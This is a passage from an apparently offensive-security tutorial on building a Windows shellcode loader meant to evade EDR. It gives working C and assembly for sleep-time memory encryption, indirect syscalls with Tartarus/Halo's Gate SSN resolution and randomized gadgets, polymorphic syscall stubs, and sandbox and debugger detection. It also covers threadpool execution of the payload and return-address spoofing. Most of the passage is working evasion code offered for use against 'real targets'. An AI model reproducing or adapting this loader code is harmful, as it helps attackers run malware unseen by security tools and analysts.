6.  `SwitchToFiber(dec_fiber)` — wakes up. The decrypt fiber flips the region back to RW, decrypts with the same RC4 key, and switches back.
    
7.  `DeleteFiber(enc_fiber)` and `DeleteFiber(dec_fiber)` — cleans up.

## Why encrypt the whole region, not just the payload

we stage our payload inside a large region full of filler (Pillar 2). If we only encrypt the payload bytes, the filler stays in plain view. A scanner that walks by and sees "large region with a small RC4-encrypted block inside it" can guess what happened. The presence of an isolated encrypted block in an otherwise unencrypted region is itself a signal.

So we encrypt the whole region. Filler and payload together, every byte. When the loader is asleep, the region is one continuous block of RC4 ciphertext. A scanner that walks by sees one big encrypted block — which is what it sees when looking at any encrypted memory. Not helpful.

The ciphertext is high-entropy, but that's fine. Any process with encrypted memory (browsers with HTTPS content, password managers, anything using DPAPI) has high-entropy pages, and nobody flags those. What scanners look for is _payload-shaped_ high entropy — a small block of encrypted bytes inside a bigger plaintext region. Uniform encryption across the region removes that signal.

## The heap obfuscation part


Here's a subtle problem. During the sleep, the loader needs to remember three things:

-   The `ObfKey` that was used to obfuscate the payload before it went into memory (from Pillar 2)
    
-   The offset where the payload sits inside the region
    
-   The total length of the payload
    

These three values are normally held in local variables on the stack. But during the sleep, the stack is not encrypted.

We need to hide them too.

The trick is to put them somewhere that survives a fiber switch but not in memory. The answer is a register — specifically `r15`. Register state is saved on the fiber's stack during a fiber switch, so it survives the switch.

The flow:

```c
uint64_t vault = rdtsc_seed() ^ ((uint64_t)rand() << 32) ^ (uint64_t)rand();
set_r15(vault);
```

We generate a random 64-bit "vault" value, put it in `r15`, then read it back:

```
int vault_ok = (get_r15() == vault);
```

```c
if (vault != 0) {
    secrets_xor((unsigned char *)obf_io,       sizeof(*obf_io),       vault);
    secrets_xor((unsigned char *)offset_io,    sizeof(*offset_io),    vault);
    secrets_xor((unsigned char *)total_len_io, sizeof(*total_len_io), vault);
}
```

`secrets_xor` is a simple repeating 8-byte XOR. The three values are now encrypted with the vault key, which only exists in `r15`. A scanner that dumps the stack sees three scrambled 64-bit words that mean nothing without the register.

```c
if (vault != 0) {
    secrets_xor((unsigned char *)obf_io,       sizeof(*obf_io),       vault);
    secrets_xor((unsigned char *)offset_io,    sizeof(*offset_io),    vault);
    secrets_xor((unsigned char *)total_len_io, sizeof(*total_len_io), vault);
}
set_r15(0);
```

values are restored, `r15` is cleared, execution continues.

## Randomized sleep duration

to randomize the duration every time. Ours:

```c
dwell_ms = 3000 + (DWORD)(rdtsc_seed() % 5001);   /* 3000..8000 */
```

Why not use `time(NULL)` to seed? Because `time()` has a resolution of one second. Two loaders started in the same second produce the same seed and therefore the same "random" sleeps. RDTSC (the CPU cycle counter) has much finer resolution, so two loaders started in the same second still get different values.

![memory proof](/assets/vmmp.png)
![edr1](/assets/edr11.png)
![edr2](/assets/edr12.png)



# Pillar 4 —  Syscall Layer: Replacing API Calls with Direct Kernel Calls


Every Windows API call you make — `VirtualAlloc`, `CreateFileA`, `VirtualProtect` — goes through a DLL called `ntdll.dll`. That DLL is the last stop before the kernel. Its functions look something like this (simplified):

```c
NtAllocateVirtualMemory:
    mov r10, rcx
    mov eax, 0x18       ; this number identifies the "allocate memory" syscall
    syscall             ; ask the kernel to do it
    ret
```

The `mov eax, 0x18` is the number of the syscall. Windows uses that number to look up which kernel function to run. The `syscall` instruction is the actual handoff from user mode to kernel mode.

Security products know this. Every EDR product, and most antivirus products, **put a hook at the top of these ntdll functions.** A hook is a small piece of code that redirects execution to the security product's own function, which logs the call and then passes it through to the real one.

So when your loader calls `VirtualAlloc` (which is really `NtAllocateVirtualMemory` under the hood), the EDR sees:

-   Which process is calling
    
-   Which function
    
-   What arguments
    
-   When
    
-   How often
    
-   Whether the arguments look normal or suspicious

## What a "direct syscall" is, and why we replaced it in the first loader

The simplest way to avoid ntdll hooks is to do the syscall yourself. Instead of calling `NtAllocateVirtualMemory`, you just write the same instructions in your own loader:

```c
mov r10, rcx
mov eax, 0x18
syscall
ret
```
Now the EDR's hook is bypassed. You never called ntdll, so its hook never fired. You gave the kernel its instruction directly, and it did what you asked.

This is called a **direct syscall**. For a few years, this was the hot new evasion technique. Tools like SysWhispers made it easy — you'd run the tool, it would spit out a C header with pre-built stubs for every syscall you wanted, and you'd include the header in your loader.

Then EDRs caught up.

Two things happened:

**First, the stubs themselves became known.** A typical SysWhispers-generated stub has a specific byte pattern. It starts with `mov eax, <SSN>`, then `mov r10, rcx`, then `syscall`, then `ret`. And critically, that byte pattern appears **inside the loader's own code section**, not inside ntdll. So an EDR that scans the loader's executable pages looking for `mov r10, rcx; mov eax, ...; syscall` finds it easily.

**Second, the return address became known.** When you execute `syscall` yourself, the instruction pointer is inside your loader's code. When the kernel finishes the syscall and returns, the return address points back into your loader. But normal Windows programs call syscalls from inside ntdll. An EDR that checks "is the return address inside ntdll or inside a private code page?" catches direct syscalls on the first check.

## What an indirect syscall is

An **indirect syscall** is the fix. The idea is simple:

-   Set up the syscall arguments yourself (which the EDR can't prevent — that's just register setup)
    
-   Put the SSN in `eax` yourself
    
-   **But jump to the `syscall` instruction inside ntdll, not run it yourself**
    

So execution looks like this:

```c
loader code:
  mov r10, rcx
  mov eax, 0x18
  jmp <address of syscall instruction inside ntdll>

ntdll at that address:
  syscall
  ret
```

Now when the syscall executes, the instruction pointer is inside ntdll. When the kernel returns, the return address is inside ntdll. The EDR that checks "is the return address in ntdll?" sees a clean answer.

And the EDR's hook? It's at the top of the ntdll function, before `mov eax`. We're jumping to the **middle** of the function, past the hook, directly to the `syscall` instruction. The hook never fires.

This is the standard technique now, used by almost every modern loader. Which means it also has signatures. Tools that generate indirect syscall stubs, in particular SysWhispers 4, produce recognizable patterns. Our implementation differs from those in specific ways, which is what the rest of this pillar is about.

## Finding the SSN when ntdll is hooked

The first problem to solve: how do we know that `NtAllocateVirtualMemory` uses SSN 0x18? On a clean system, you can just read the `mov eax, 0x18` bytes at the start of the function. But on a system with an EDR, that start is covered by a hook. The `mov eax, 0x18` bytes have been overwritten with a `jmp` to the EDR's code.

We need another way to find the number.

### Approach 1 — Tartarus Gate

Tartarus Gate walks up and down in memory from the function's address, looking for a nearby function whose `mov eax` bytes are still intact.

The logic:

-   Try reading the SSN directly at the current address. If it's `mov r10, rcx; mov eax, <SSN>`, use that SSN.
    
-   Otherwise, look 32 bytes earlier (one function earlier — ntdll functions are laid out 32 bytes apart in the address space). If that function's `mov eax` is intact, we know the SSN of _that_ function. Our target function is one entry later, so its SSN is _that_ SSN plus 1. Add one and return.
    
-   If that didn't work, look 32 bytes later. Same idea, but subtract 1 from the found SSN.
    
-   Repeat up to 16 entries in each direction.
    
-   If both directions produce a candidate, pick whichever is closer to our target.
    

The "32 bytes apart" assumption is true for ntdll because functions in ntdll are laid out in a specific order, one every 32 bytes. Even if the function bodies are hooked, the layout is preserved. So finding _any_ intact neighbor gives us enough information to compute our target's SSN.

The reason we go 16 entries in each direction is that hooks are usually not applied to _every_ function — EDRs hook only the syscalls they care about. If our target is hooked, there's almost certainly an intact function within 16 entries in either direction.

### Approach 2 — Halo's Gate

Halo's Gate is a simpler variant of the same idea. Instead of computing which direction is closer, it just walks outward and takes the first hit:

-   Try reading directly. If intact, use it.
    
-   Otherwise, for `i` from 1 to 16:
    
    -   Look `i` entries up. If intact, return SSN + i.
        
    -   Look `i` entries down. If intact, return SSN - i.
        

The difference from Tartarus is only in edge cases (functions where one direction reaches farther than the other). Tartarus is slightly better because it picks the closest match; Halo's is faster because it stops at the first hit.

**Which one we use first**  We do the opposite  Tartarus first, Halo second

 Tartarus handles more kinds of hook than Halo. If an EDR hooks with a `call` instruction instead of a `jmp`, Tartarus can still find a clean neighbor; Halo sometimes can't.
   
    

### Approach 3 — read from disk

If both gates fail (which happens rarely — it means ntdll is hooked almost everywhere), the last resort is to load a **fresh copy** of `ntdll.dll` from disk, but with the loader flag `DONT_RESOLVE_DLL_REFERENCES`. That flag tells Windows to map the DLL into memory without running its init code and without applying any hooks. The copy is completely clean, and we can read the SSN from it directly.

```c
HMODULE h = LoadLibraryExA(path, NULL, DONT_RESOLVE_DLL_REFERENCES);
void *proc = (void *)GetProcAddress(h, func_name);
// read the mov eax, <SSN> from proc
```

### The full order

```c
static int resolve_ssn(const char *fn, uint32_t *out, const char **via) {
    if (!g_ntdll_base) {
        g_ntdll_base = (uintptr_t)peb_find_ntdll();
        if (!g_ntdll_base) return 0;
    }
    void *proc = peb_get_export(g_ntdll_base, fn);
    if (!proc) return 0;
    int ssn = resolve_ssn_tartarus((unsigned char *)proc);
    if (ssn >= 0) { *out = (uint32_t)ssn; *via = "tartarus"; return 1; }
    ssn = resolve_ssn_halo((unsigned char *)proc);
    if (ssn >= 0) { *out = (uint32_t)ssn; *via = "halo"; return 1; }
    ssn = read_ssn_from_disk(fn);
    if (ssn >= 0) { *out = (uint32_t)ssn; *via = "disk"; return 1; }
    return 0;
}
```

##  gadget pool — why do we even need hundreds of `syscall` addresses


We established that the indirect syscall should jump to the `syscall` instruction inside ntdll. But there are **many**  `syscall` instructions in ntdll — typically around 50 to 100. Each one is inside a different ntdll function. Which one should we jump to?

If we always jump to the same one (say, the one inside `NtAllocateVirtualMemory`'s stub), an EDR can watch for that. "Did this process jump to the `syscall` instruction inside NtAllocateVirtualMemory without going through the function's entry point?" That's a detectable pattern.

The fix is to pick a **different gadget every time**. We have ~50-100 candidates, and we shuffle through them randomly. The same SSN (say, `NtAllocateVirtualMemory` with SSN 0x18) is invoked through a different gadget each call, so no single gadget's address appears repeatedly in any trace.

The pool building walks ntdll's `.text` section looking for the two-byte sequence `0F 05` (the `syscall` opcode) followed by `C3` (the `ret` opcode). Every match is a valid gadget:

```c
static int build_gadget_pool(void) {
    if (!g_ntdll_base) return 0;
    unsigned char *base = (unsigned char *)g_ntdll_base;
    // ... parse PE headers to find .text section ...
    g_gadget_count = 0;
    for (uint32_t off = 0; off + 3 <= vsize && g_gadget_count < 256; off++) {
        if (text[off] == 0x0F && text[off+1] == 0x05 && text[off+2] == 0xC3) {
            g_gadget_pool[g_gadget_count++] = (uintptr_t)(text + off);
        }
    }
    return g_gadget_count > 0;
}
```

We pick from the pool using RDTSC (the CPU cycle counter) modded by the pool size:

```c
static uintptr_t pick_gadget(void) {
    if (g_gadget_count == 0) return 0;
    return g_gadget_pool[rdtsc() % g_gadget_count];
}
```

The weakness of RDTSC is that the low bits (which `% g_gadget_count` uses) have high variance on different CPUs. On some systems, the low bits are almost always 0, which means the gadget selection clusters on one or two entries. The full fix is to shift RDTSC down before modding, but the current version doesn't — the assumption is that on modern CPUs the low bits are random enough. If we ever see gadget clustering in a debug trace, that's the fix.

## Building the stub — three variations of the same move

Every indirect syscall stub needs to do four things, in order:

1.  Set `eax` to the SSN
    
2.  Set `r10` to `rcx` (Windows syscall ABI needs the first argument in `r10`, but the calling convention passes it in `rcx`)
    
3.  (Optional) Some NOPs to vary the byte pattern
    
4.  Jump to the gadget address
    

If everyone built stubs the same way, they'd all be signatured. So we add three variations:

### Variation 1 —  canonical form

```asm
mov eax, <SSN>       ; 5 bytes: B8 xx xx xx xx
mov r10, rcx         ; 3 bytes: 4C 8B D1
nop (x0..5)          ; 0-5 bytes: 90 90 90 ...
jmp [rip+0]          ; 6 bytes: FF 25 00 00 00 00
<8-byte gadget addr> ; the address of syscall;ret inside ntdll
```

### Variation 2 — same semantic, different bytes

```c
mov eax, <SSN>       ; 5 bytes
mov r10, rcx         ; 3 bytes: 49 89 CA — same effect as 4C 8B D1, different encoding
nop (x0..5)
jmp [rip+0]
<gadget addr>
```

`49 89 CA` is `mov r10, rcx` in the "mov r64, r/m64" encoding, while `4C 8B D1` is the "mov r/m64, r64" encoding. Both do the same thing. But they look completely different to a byte scanner

### Variation 3 —  "stack dance"

```c
mov eax, <SSN>       ; 5 bytes
push rcx             ; 1 byte: 51
pop r10              ; 1 byte: 41 5A
nop (x0..5)
jmp [rip+0]
<gadget addr>
```

Instead of moving `rcx` to `r10` directly, we push `rcx` on the stack and pop it into `r10`. That's two instructions instead of one, but they have the same effect. And again, the bytes are completely different.

For each stub, we randomly pick one of the three. Combined with random NOP count (0-5), the number of possible byte patterns per SSN is 3 × 6 = 18. A scanner that hardcodes "look for `B8 ?? ?? ?? ?? 4C 8B D1 0F 05 C3`" catches one of eighteen patterns. To catch all eighteen, the scanner needs a rule that's general enough to also match legitimate JIT-generated code — which defeats the purpose.


A NOP (`90`) is an instruction that does nothing. It advances the instruction pointer by 1 byte and continues.

We insert 0-5 NOPs between `mov r10, rcx` and the `jmp`. This is not a landing pad — execution flows straight through it. The purpose is purely to change the byte pattern of the stub. Stub with 0 NOPs has one signature; stub with 5 NOPs has a different signature; stub with 3 NOPs has a third.

###  `jmp [rip+0]` trick

The instruction `FF 25 00 00 00 00` is `jmp qword ptr [rip+0]`. It reads 8 bytes starting at the instruction pointer (right after the jmp), treats them as an address, and jumps there. Since the 8 bytes immediately after the jmp are the gadget address, this is a jump to the gadget address.

This is how indirect syscall stubs jump to ntdll without embedding a hardcoded RVA. The gadget address is written by the loader at stub-build time, so it's always correct for the current run, even if ntdll got rebased.

Putting it all together, here's what happens when the loader calls `alloc_syscall`:

```c
static NTSTATUS alloc_syscall(HANDLE process, PVOID *base, ULONG_PTR zb,
                              PSIZE_T size, ULONG type, ULONG prot) {
    uint32_t ssn = 0;
    if (!get_cached_ssn("NtAllocateVirtualMemory", &ssn)) return 0xC0000001;
    uintptr_t gadget = pick_gadget();
    void *stub = build_indirect_stub(ssn, gadget);
    NtAllocateVirtualMemory_t fn = (NtAllocateVirtualMemory_t)stub;
    NTSTATUS st = fn(process, base, zb, size, type, prot);
    free_stub_secure(stub);
    return st;
}
```

1.  **Get the SSN.** Cached from startup (already resolved by `resolve_ssn`).
    
2.  **Pick a gadget.** A random `syscall; ret` address in ntdll.
    
3.  **Build a stub.** Three random choices: `mov r10, rcx` variant, NOP count, gadget address.
    
4.  **Call the stub.** The stub sets up `eax` and `r10`, then jumps to ntdll's `syscall` instruction. From the loader's perspective, this is a normal function call.
    
5.  **Free the stub.** After the syscall returns, the stub's memory is zeroed out and freed.
    

Step 5 is important. If we left the stub in memory, a scanner could find it after the fact. We overwrite the stub's page with random bytes before freeing, so even a memory dump taken right after the free doesn't show the stub. This is `free_stub_secure`:

```c
static void free_stub_secure(void *stub) {
    if (!stub) return;
    unsigned char *p = (unsigned char *)stub;
    DWORD old = 0;
    if (VirtualProtect(p, 0x1000, PAGE_READWRITE, &old)) {
        for (size_t i = 0; i < 0x1000; i++) p[i] = (unsigned char)(rand() & 0xFF);
    }
    VirtualFree(stub, 0, MEM_RELEASE);
}
```

![windbg](/assets/dbg.png)
![windbg](/assets/dbg2.png)

# Pillar 5 — Anti-Emulation: Dont let them spy on you


A sandbox is an isolated environment where security products run suspicious binaries and watch what happens. The point of the sandbox is to learn what the binary does without risking a real machine. As the loader author, this is the worst possible place for your code to end up — the sandbox has no consequences, an analyst is watching every action, and everything the loader does is logged for a report.

So the loader needs to figure out, at the very start, whether it's in a sandbox or on a real endpoint. If it's in a sandbox, it should do nothing interesting and shut up. No payload, no C2 traffic, no memory tricks — just a boring little process that does nothing and exits.

thats what we are going to do exactly in this pillar

## Why the obvious checks don't work anymore

There are a bunch of sandbox-detection techniques that were popular like when your grandpa started hacking and still show up in tutorials:

-   Check for `vmware.exe`, `vboxservice.exe`, `vmtoolsd.exe` in the process list
    
-   Check for MAC address prefixes that belong to VMware (00:0C:29, 00:50:56) or VirtualBox (08:00:27)
    
-   Check for registry keys like `HKLM\SOFTWARE\VMware, Inc.`
    
-   Check for specific files in `C:\Windows\System32\drivers\` (vmhgfs.sys, vboxguest.sys)
    
-   Check for window titles like "VirtualBox"

Modern sandboxes hide their markers. VMware now lets you rename `vmware.exe` to anything you want. MAC addresses can be spoofed. Registry keys can be cleaned. Driver files can be loaded without their original names. The sandbox you're actually up against doesn't look like the sandbox from 2014.

## Check 1 — CPUID hypervisor brand

The CPU has a special instruction called `CPUID`. It returns information about the processor. Most of it is boring (vendor name, feature flags, cache size), but one leaf — `0x40000000` — is reserved for hypervisors (the software that runs VMs). When a program executes `CPUID` with `0x40000000` as the input, the result is either:

-   All zeros, if the CPU is bare metal (not virtualized)
    
-   A 12-byte brand string, if the CPU is virtualized

Every hypervisor sets its own brand string:

VMware: `VMwareVMware`
VirtualBox: `VBoxVBoxVBox`
Hyper-V: `Microsoft Hv`

And so on

The naive check is to bail if the brand string is non-empty. That catches VMware, VirtualBox, KVM, Xen, Parallels, and every other consumer hypervisor. But it also catches Hyper-V — and Hyper-V is not a sandbox.

Hyper-V is Microsoft's built-in hypervisor, enabled by default on most Windows 11 corporate installs (for features like Credential Guard, VBS, and Windows Subsystem for Linux). An enterprise laptop sitting in a real office is probably running Hyper-V. A loader that bails on Hyper-V would fail on half of its real targets.

So our check is more specific: **bail if the brand string is non-empty AND does not contain "Microsoft Hv".**

```c
static int check_cpuid_brand(void) {
    unsigned int regs[4] = {0, 0, 0, 0};
    cpuid_leaf(0x40000000u, 0, regs);

    /* All zero = bare metal, allow */
    if (regs[0] == 0 && regs[1] == 0 && regs[2] == 0 && regs[3] == 0) {
        return 1;
    }

    /* Non-empty brand. Decode it and check if it's Microsoft Hv */
    char brand[13] = {0};
    memcpy(brand + 0, &regs[1], 4);   /* EBX */
    memcpy(brand + 4, &regs[2], 4);   /* ECX */
    memcpy(brand + 8, &regs[3], 4);   /* EDX */

    if (memcmp(brand, "Microsoft Hv", 12) == 0) {
        return 1;  /* Hyper-V is fine */
    }

    return 0;  /* Anything else = bail */
}
```

The 12 bytes are the hypervisor's name, split across three 4-byte registers (EBX, ECX, EDX). Each register holds 4 ASCII characters, and we assemble them into a 12-character string. Simple.

The weakness of this check is that a hypervisor can _lie_ — VMware lets you change the brand string through a config file. But changing the brand string from `VMwareVMware` to `Microsoft Hv` requires the operator to know our check depends on it, and most sandbox operators don't bother.


## Check 2 — RDTSC timing delta


`RDTSC` is another CPU instruction. It stands for "Read Time-Stamp Counter" and it returns the current CPU cycle count. Every CPU cycle, the counter goes up by one. So the difference between two `RDTSC` reads tells you exactly how many cycles passed between them.

On real hardware, a simple operation like "allocate 4 KB of memory and write 0x41 into every byte" takes roughly 5,000 to 15,000 cycles. The memory is already cached, the writes are fast, and the whole thing is over in a few microseconds.

Inside an emulator (QEMU without hardware acceleration, Wine under certain configurations, some sandboxing tools that interpret every instruction), the same operation takes **orders of magnitude more cycles** — 500,000, sometimes millions. The emulator has to translate every instruction, every memory access, every branch. The slowdown factor is roughly 50-1000× depending on the emulator.

The check measures this:

```c
static int check_rdtsc_delta(void) {
    uint64_t min_delta = ~0ULL;

    /* Take the min of 3 runs to filter out noise from other processes */
    for (int iter = 0; iter < 3; iter++) {
        uint64_t t0 = rdtsc();
        void *p = VirtualAlloc(NULL, 0x1000, MEM_COMMIT, PAGE_READWRITE);
        if (p) {
            memset(p, 0x41, 0x1000);
            VirtualFree(p, 0, MEM_RELEASE);
        }
        uint64_t t1 = rdtsc();

        uint64_t delta = t1 - t0;
        if (delta < min_delta) min_delta = delta;
    }

    /* 500,000 cycles is generous for real hardware */
    if (min_delta > 500000) {
        return 0;  /* Bail — we're probably emulated */
    }
    return 1;
}
```

**Take the minimum of multiple runs.** If we just ran the operation once, we might get unlucky and catch a moment when the CPU was busy with a background task (Windows Update, antivirus scan, another process on the same core). That would look like emulation slowdown when it's really just a busy machine. By running it three times and taking the fastest, we get the "best case" timing on this machine. A real machine's best case is always fast. An emulator's best case is always slow.

**500,000 cycles as the threshold.** On a modern CPU at 3 GHz, 500,000 cycles is 1/6000 of a second — about 167 microseconds. That's generous for the actual operation (a few microseconds), so it won't false-positive on a real machine even under load. But it's low enough to catch an emulator, where even the best case is usually 10× to 100× slower than this.

Like every other check, this one can be defeated. An emulator could fake the `RDTSC` output, making it return fast-looking times. But doing that correctly (accounting for the emulator's actual slowdown without exceeding real-hardware speeds) is difficult and error-prone. Most emulators don't bother.


## Check 3 — Debug port via syscall

If a program has a debugger attached (WinDbg, x64dbg, OllyDbg, or the built-in debugger inside a sandbox's analysis engine), Windows has a special field in the process structure that points to the debugger. It's called the **DebugPort**.

The classic check for a debugger is `IsDebuggerPresent()`, exported from kernel32. Every analyst who knows what they're doing puts a breakpoint on `IsDebuggerPresent` and makes it always return 0. So the loader that uses it never detects the debugger.

The fix is to skip `IsDebuggerPresent` entirely and ask the kernel directly, using the indirect syscall infrastructure from Pillar 4:

```c
static int check_debug_port(void) {
    ULONG_PTR port = 0;
    ULONG     ret  = 0;
    NTSTATUS  st   = qip_syscall(GetCurrentProcess(), 7 /*ProcessDebugPort*/,
                                 &port, (ULONG)sizeof(port), &ret);
    if (st != 0) return 0;   /* Call failed, treat as suspicious */
    if (port != 0) return 0; /* Debugger attached */
    return 1;
}
```

Two things to notice:

**We're calling `NtQueryInformationProcess` with class 7.** Class 7 is `ProcessDebugPort`, which returns 0 if no debugger is attached and a non-zero value (usually `0xFFFFFFFF`) if one is. The syscall goes through the indirect stub from Pillar 4, so the EDR's hook on the ntdll function never fires.

**We're using `GetCurrentProcess()` for the handle.** That returns a pseudo-handle (`0xFFFFFFFFFFFFFFFF` or similar), which the kernel resolves to the current process. It's fast and doesn't require opening the process explicitly.

## Check 4 — hardware resource correlation

Sandboxes are usually small. They run on VMs with modest resources because the sandbox vendor has to run many sandboxes per physical host. A typical sandbox has:

-   1 or 2 virtual CPUs
    
-   2 GB to 4 GB of RAM
    
-   40 GB of disk (usually thin-provisioned)
    

A real endpoint — the kind of machine a loader actually wants to run on — has:

-   4 to 16 CPUs (hyperthreading counts as 2)
    
-   8 GB to 32 GB of RAM
    
-   256 GB to 1 TB of SSD
    

The overlap between the two is small. Very few real machines have fewer than 2 CPUs. Very few have less than 4 GB of RAM ( at least in 2027). So the check is:

```c
static int check_hw_resources(void) {
    unsigned char sbi[0x40];
    memset(sbi, 0, sizeof(sbi));
    ULONG    ret = 0;
    NTSTATUS st  = qsi_syscall(0 /*SystemBasicInformation*/, sbi, sizeof(sbi), &ret);
    if (st != 0) return 0;

    /* Parse the returned struct: offset 0x08 is page size,
     * 0x0C is number of physical pages, 0x38 is number of processors */
    uint32_t page_size = *(uint32_t *)(sbi + 0x08);
    uint32_t num_phys  = *(uint32_t *)(sbi + 0x0C);
    uint32_t num_procs = *(uint32_t *)(sbi + 0x38);

    if (page_size == 0) return 0;

    /* Total RAM = pages × page size, converted to MB */
    uint64_t ram_mb = ((uint64_t)num_phys * (uint64_t)page_size) / (1024ULL * 1024ULL);

    /* Bail if fewer than 2 CPUs or less than 2 GB RAM */
    if (num_procs < 2) return 0;
    if (ram_mb < 2048) return 0;

    return 1;
}
```

`SystemBasicInformation` (class 0) is a single query that returns both CPU count and total RAM in one struct. The struct has a fixed layout across all supported Windows versions:

Offset

Field

0x00

Reserved

0x04

Timer resolution

0x08

Page size (bytes)

0x0C

Number of physical pages

0x10

Lowest physical page

0x14

Highest physical page

0x38

Number of processors

Total RAM in bytes = `Number of physical pages × Page size`. Convert to MB by dividing by 1024 twice.

**The check is intentionally loose.** Two CPUs and 2 GB RAM is the absolute minimum. A modern Windows 11 laptop has 8 CPUs (4 cores × 2 hyperthreads) and 8 GB minimum. So even a small laptop comfortably passes.

Some people make this check stricter (< 4 CPUs, < 8 GB). We don't, because a real target might be a thin-client or a constrained workstation. Being too aggressive here means failing on machines the loader actually wants to run on.


we are using four different checks and functions to  make sure that our loader wont be executed in a sandbox and also to make it harder to patch the checks and bypass them in debuggers or disassemblers  


![vm check1](/assets/hostcheck.png)
![vm check2](/assets/vmme.png)

# Threadless Execution: finally we can execute it! ( i mean run it obviously )


The payload is in memory. It's decrypted. It's ready. The only thing left is to actually start running it.


So Pillar 6 is about two things:

1.  **Making the thread itself less suspicious.** If we can start the payload on a thread that already exists, that thread was created by a legitimate Windows mechanism (the threadpool), and its start address is a known DLL — not the payload.
    
2.  **Making the payload's execution less suspicious.** Even if the thread is fine, the callstack from "legitimate Windows function" down to "shellcode in a private page" is a clear signature. We need to make that callstack look like it stays inside known modules.


## Part 1 — Threadless execution


The core idea: there is absolutely no need  create a new thread. Use a thread that already exists and is owned by Windows.

The mechanism is the **Windows threadpool**. This is a system-wide pool of worker threads that Windows maintains on every process. Applications submit "work items" to the pool, the pool schedules them onto idle threads, and the work runs on a thread that was created by `ntdll.dll` at process startup. The thread's start address is `ntdll!TppWorkerThread`, which is a known, signed function inside a known DLL.


The API:

```c
static int execute_threadless(void *remote, size_t len) {
    PTP_POOL pool = CreateThreadpool(NULL);
    if (!pool) return 0;

    TP_CALLBACK_ENVIRON env;
    InitializeThreadpoolEnvironment(&env);
    SetThreadpoolCallbackPool(&env, pool);

    HMODULE k32 = GetModuleHandleA("kernel32.dll");
    if (k32) {
        SetThreadpoolCallbackLibrary(&env, k32);
    }
    SetThreadpoolCallbackPriority(&env, TP_CALLBACK_PRIORITY_HIGH);

    PTP_WORK work = CreateThreadpoolWork(work_callback, remote, &env);
    if (!work) {
        DestroyThreadpoolEnvironment(&env);
        CloseThreadpool(pool);
        return 0;
    }

    SubmitThreadpoolWork(work);
    return 1;
}
```

There's a lot going on here. don't worry. Let's walk through it.

### `CreateThreadpool(NULL)`

Creates a private threadpool owned by us. Not the system-wide default pool. A pool whose lifetime we control. This is important because we can tune it.

### `SetThreadpoolCallbackLibrary(env, kernel32.dll)`

This is the interesting one. It tells the threadpool "keep this DLL loaded for as long as the pool exists." Semantically, it says the pool's lifetime is tied to `kernel32.dll`. In practice, `kernel32` is loaded for the entire process lifetime, so the pool inherits that lifetime.

### `SetThreadpoolCallbackPriority(env, HIGH)`

The default priority for threadpool work is normal. High priority dispatches sooner. why do we do this? :

 It reduces the "queue delay" — the gap between submitting work and the work starting. A low-priority work item might sit in the queue for seconds while other work runs.

### `CreateThreadpoolWork(work_callback, remote, &env)`

Submits `work_callback` as the function to run when the pool dispatches. `remote` is the parameter passed to the callback — in our case, the payload's entry address. `env` is our environment (pool + library + priority).

### `SubmitThreadpoolWork(work)`

Queues the work item for dispatch. The pool's worker threads will pick it up on the next scheduling tick, usually within a few milliseconds.

The end result: our `work_callback` runs on a thread that was created by `ntdll.dll`, is owned by the Windows threadpool, and has `TppWorkerThread` as its start address. No `CreateThread`, no `CreateRemoteThread`, no `QueueUserAPC`

## Part 2 — Stack spoofing

`work_callback` starts running on a `TppWorkerThread` thread, but it's about to call our payload. The moment it does, the callstack looks like:

```c
ntdll!TppWorkerThread
    → ntdll!TppWorkpExecuteCallback  (windows internals)
    → threadpool worker callback
    → work_callback                  (our function)
    → payload                        (the shellcode)
   ```
 

The bottom three frames (`work_callback`, and anything below it) are inside a private memory region. No `.pdata` entry covers them. No DLL mapping backs them. They're anonymous code in an anonymous page.

Modern EDR products walk the callstack when a sensitive operation happens. Any of these triggers a stack walk:

-   A `syscall` instruction (though our Pillar 4 stubs already handle this)
    
-   A sensitive function like `VirtualAlloc` (called from a thread)
    
-   A network operation
    
-   Access to a known-sensitive resource
    

When they walk, they check: does every frame above the current one have a backing `.pdata` entry and belong to a loaded module? If yes, the callstack is considered "trustworthy." If no, the call is flagged.

The signature they look for: **"sensitive operation with a return address outside any loaded module."** That's what our loader currently triggers.

The fix is stack spoofing — replacing the return address on the stack with an address that points inside a loaded DLL, so the stack walker thinks the call came from a legitimate module. The `call payload` instruction pushes the return address onto the stack. That address is inside `work_callback`, which is our code. When `payload` finishes (or calls something sensitive), the stack walker sees `work_callback`'s address. To hide this, we replace that return address with an address inside a loaded module — specifically, inside `kernel32.dll`. When `payload` finishes or calls something sensitive, the stack walker sees a kernel32 address. To the walker, it looks like the payload was called from kernel32, which is a legitimate Windows module.

```c
static VOID CALLBACK work_callback(PTP_CALLBACK_INSTANCE Instance, PVOID Context, PTP_WORK Work) {
    (void)Instance; (void)Work;
    StagerJob *job = (StagerJob *)Context;
    if (!job || !job->entry) return;

    /* Save the caller's frame pointer so we can restore it */
    void *fp = __builtin_frame_address(0);
    if (!fp) {
        /* No frame pointer — fall back to direct call */
        ((void (*)(void *))job->entry)(job->ctx);
        return;
    }

    /* rbp + 8 is the return address slot */
    uintptr_t *ret_slot = (uintptr_t *)((char *)fp + 8);
    uintptr_t orig_ret  = *ret_slot;
    uintptr_t gadget    = pick_k32_gadget();
    if (gadget == 0) {
        ((void (*)(void *))job->entry)(job->ctx);
        return;
    }

    /* Compiler barrier — tell the optimizer not to reorder */
    __asm__ __volatile__("" ::: "memory");
    *ret_slot = gadget;
    __asm__ __volatile__("" ::: "memory");

    /* Run the payload */
    ((void (*)(void *))job->entry)(job->ctx);

    /* If the payload returns, restore the original return address */
    __asm__ __volatile__("" ::: "memory");
    *ret_slot = orig_ret;
    __asm__ __volatile__("" ::: "memory");
}
```

## Part 5 — Self-erasing stubs

This is a small addition to Pillar 4, but it belongs with Pillar 6 because it's about execution-time hygiene.The overwrite is 4096 bytes (one full page) of `rand()` output. This is done even though the stub is only 20-30 bytes long — the idea is that the _whole page_ should look random,



# Pillar 7 — Obfuscation: don't let any string slip away 

By the end of Pillar 6, the loader work and It hides payload in PNG carriers, stages them in fragmented memory, encrypts them during sleep, bypasses ntdll hooks with indirect syscalls, refuses to run in sandboxes, and executes from the threadpool with a clean callstack.

But if you run `strings loader.exe` on it, you see this:

```c
pillar5: chain disabled via LOADER_ANTIEMU_DISABLE
pillar5: [1/4] CPUID: bare metal (no hypervisor) OK
pillar5: [2/4] RDTSC: min delta=%llu (thr=%llu) OK
fiber_sleep_mask
anti_emu_phase_a
check_cpuid_brand
resolve_ssn_tartarus
NtAllocateVirtualMemory
NtProtectVirtualMemory
VirtualAlloc
VirtualProtect
LOADER_ANTIEMU_DISABLE
........
```

that is terrible! for edrs that are very aggressive on signature and static detection  Like elastic it will definitely  caught you red handed 

